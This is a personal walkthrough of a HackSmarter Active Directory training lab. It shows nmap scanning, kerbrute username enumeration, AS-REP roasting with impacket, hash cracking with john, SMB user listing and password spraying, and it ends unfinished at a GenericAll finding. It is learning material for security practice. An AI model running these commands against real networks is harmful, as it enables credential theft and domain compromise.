# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/44957585-a851-4728-858e-6916c2ef34c0/take/32-enumeration---part-2
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


%%
DOMAIN=
IP=
USER=
PASS=
%%

## Enumeration 

#### Nmap

```
nmap -p53,80,135,139,389,445,636,3268,3389,9389,49664,49667,49677,49719 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000


PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.2.12)
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Index - Sysco MSP
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: SYSCO.LOCAL, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: SYSCO.LOCAL, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2027-01-01T04:02:59+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.SYSCO.LOCAL
| Not valid before: 2026-12-23T05:41:50
|_Not valid after:  2027-06-24T05:41:50
| rdp-ntlm-info: 
|   Target_Name: SYSCO
|   NetBIOS_Domain_Name: SYSCO
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: SYSCO.LOCAL
|   DNS_Computer_Name: DC01.SYSCO.LOCAL
|   Product_Version: 10.0.20348
|_  System_Time: 2027-01-01T04:02:20+00:00
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49719/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2027-01-01T04:02:19
|_  start_date: N/A
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 136.05 seconds
```

#### Found Potential Username

![](assets/Pasted%20image%2020270101120601.png)

#### Make up users.txt (DIY)

```
Greg Shields
Sarah Jhonson
Jack Dowland
Lainey Moore

greg.ghields
sarah.jhonson
jack.dowland
lainey.moore

l.moore
g.ghields
s.jhonson
j.dowland
l.moore

ghields.greg
jhonson.sarah
dowland.jack
moore.lainey

g.greg
j.sarah
d.jack
m.lainey

```

%%
DOMAIN=SYSCO.LOCAL
IP=10.1.197.113
USER=jack.dowland
PASS=
%%

#### Kerbrute to find the validusers.txt (Again, this tool's as-rep hash was wrong to me)

```
kerbrute userenum -d $DOMAIN --dc $IP users.txt

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 01/01/27 - Ronnie Flathers @ropnop

2027/01/01 12:17:01 >  Using KDC(s):
2027/01/01 12:17:01 >   10.1.197.113:88

2027/01/01 12:17:01 >  [+] VALID USERNAME:       lainey.moore@SYSCO.LOCAL
2027/01/01 12:17:03 >  [+] jack.dowland has no pre auth required. Dumping hash to crack offline:
$krb5asrep$18$jack.dowland@SYSCO.LOCAL:0b3e87b6f03416c79bbc39f040ed8665$93f46879824c116f8d885e522d4af844e912df153f6ce101e68c8d46268e9a088cd5f4c55c08e28f6d84d79fe8cbd063dfde15a3eb8de905070e842eb8da8f18952cc2593a4aa1535b497e2b27842fc2acaa525faa22faf882a9e5fb6d95d81a51984e6711a56163e70592d831f43d49176d972a707d2aa3a837142abb1d5f56d6c0a735dc7a02a5568eea5b7a7d06a2986d039be387ea97d64c68ddc5f2847138227048baa23b63e7b08a39f3ef58fcb57bb10e16004459f221246535ef6ab58e0e174fc24198bf1e47cfb7918d876d960101e05179836361420964404d9932ecf35203aa5a141f87c1afe9deba37768bb93e6b7ad95c7f6754cfe11778                                            
2027/01/01 12:17:03 >  [+] VALID USERNAME:       jack.dowland@SYSCO.LOCAL
2027/01/01 12:17:03 >  Done! Tested 21 usernames (2 valid) in 1.856 seconds
```

#### As-rep 

```
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Sysco]
└─$ DOMAIN=SYSCO.LOCAL
IP=10.1.197.113
USER=jack.dowland
PASS=
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Sysco]
└─$ impacket-GetNPUsers  $DOMAIN/$USER:$PASS -dc-ip $IP -request -format john -outputfile asrep_hash.txt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Password:
[*] Cannot authenticate jack.dowland, getting its TGT
$krb5asrep$jack.dowland@SYSCO.LOCAL:f4cf2e1be7902af38672492ce7e47fc9$1e191fefbbe4c64310f09f89d092687ae8747cdc69b084227c20daa26a5cb682e02610f57e68e74e6f42c2e985e547933dbac790f51d695a3595100aa8ceb10211375c6a48dd89d017c3dd94a2a93f8ad7462955df1a840f7628d69ad34fd839a09617d1b6532309558691f588a76f23673b6fedc53f5ba7e30d09b958f631328fc27342edd02f72e93cc44989fa17432918b6db1c37559e0ae00dba9de2253f3adf4f7fe2a89ab4158d19854f64224ea5e4163feb482d95f2c942f20b069d2f726df7757dee8d9fbbb0743fb0f516ce948d8fc812cbd278d0e42db14501eae9f331e0c5cd6381c8c3f8

```

```
$krb5asrep$jack.dowland@SYSCO.LOCAL:f4cf2e1be7902af38672492ce7e47fc9$1e191fefbbe4c64310f09f89d092687ae8747cdc69b084227c20daa26a5cb682e02610f57e68e74e6f42c2e985e547933dbac790f51d695a3595100aa8ceb10211375c6a48dd89d017c3dd94a2a93f8ad7462955df1a840f7628d69ad34fd839a09617d1b6532309558691f588a76f23673b6fedc53f5ba7e30d09b958f631328fc27342edd02f72e93cc44989fa17432918b6db1c37559e0ae00dba9de2253f3adf4f7fe2a89ab4158d19854f64224ea5e4163feb482d95f2c942f20b069d2f726df7757dee8d9fbbb0743fb0f516ce948d8fc812cbd278d0e42db14501eae9f331e0c5cd6381c8c3f8:musicman1
```

%%
DOMAIN=SYSCO.LOCAL
IP=10.1.197.113
USER=jack.dowland
PASS=musicman1
%%
#### User Emulate

```
nxc smb "$IP" -u "$USER" -p "$PASS" --users                                                
SMB         10.1.197.113    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SYSCO.LOCAL) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.197.113    445    DC01             [+] SYSCO.LOCAL\jack.dowland:musicman1 
SMB         10.1.197.113    445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.

^CSMB         10.1.197.113    445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.197.113    445    DC01             Administrator                 2025-10-18 02:57:08 0       Built-in account for administering the computer/domain 
SMB         10.1.197.113    445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.1.197.113    445    DC01             krbtgt                        2025-10-18 04:20:44 0       Key Distribution Center Service Account 
SMB         10.1.197.113    445    DC01             jack.dowland                  2025-10-18 04:48:47 0       Helpdesk Tier 1 
SMB         10.1.197.113    445    DC01             lainey.moore                  2025-10-18 04:50:14 0       System Engineer 
SMB         10.1.197.113    445    DC01             greg.shields                  2025-10-18 04:51:59 0       System Administrator 

```

#### I tried bloodhound but didn't find any **privilege**. But ferbuster the web server, I found some interesting directory

![](assets/Pasted%20image%2020270101134233.png)

#### Try jack.dowland:musicman1 to login in . Because he is Helpdesk Tier 1 from the description above

![](assets/Pasted%20image%2020270101134613.png)

#### From the email and the attachment, I found the credentials 
```
lainey.moore:$1$mERr$isugnYiHsjHT.i.tc2GDY
```

%%
DOMAIN=SYSCO.LOCAL
IP=10.1.197.113
USER=lainey.moore
PASS=Chocolate1
%%

#### Crack the hash

```
john hash_test --wordlist=/usr/share/wordlists/rockyou.txt
Warning: detected hash type "md5crypt", but the string is also recognized as "md5crypt-long"
Use the "--format=md5crypt-long" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 128/128 ASIMD 4x2])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Chocolate1       (?)     
1g 0:00:00:00 DONE (2027-01-01 13:53) 2.222g/s 131200p/s 131200c/s 131200C/s beauty3..CONNIE
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

#### Access the Remote previlege
![](assets/Pasted%20image%2020270101135538.png)
## Initial Access 

## Post Exploitation 
#### Hidden credential finding

![](assets/Pasted%20image%2020270101140353.png)

#### Password spraying
![](assets/Pasted%20image%2020270101140518.png)

```
greg.shields:5y5coSmarter2025!!!
```

%%
DOMAIN=SYSCO.LOCAL
IP=10.1.197.113
USER=greg.shields
PASS='5y5coSmarter2025!!!'
%%

## Privilege Escalation 

#### Found the GenericAll and extra to the Default Domain policy

![](assets/Pasted%20image%2020270101140816.png)

#### I put on hold here 
## Flags  

**Try youself**
## Takeaway 


## References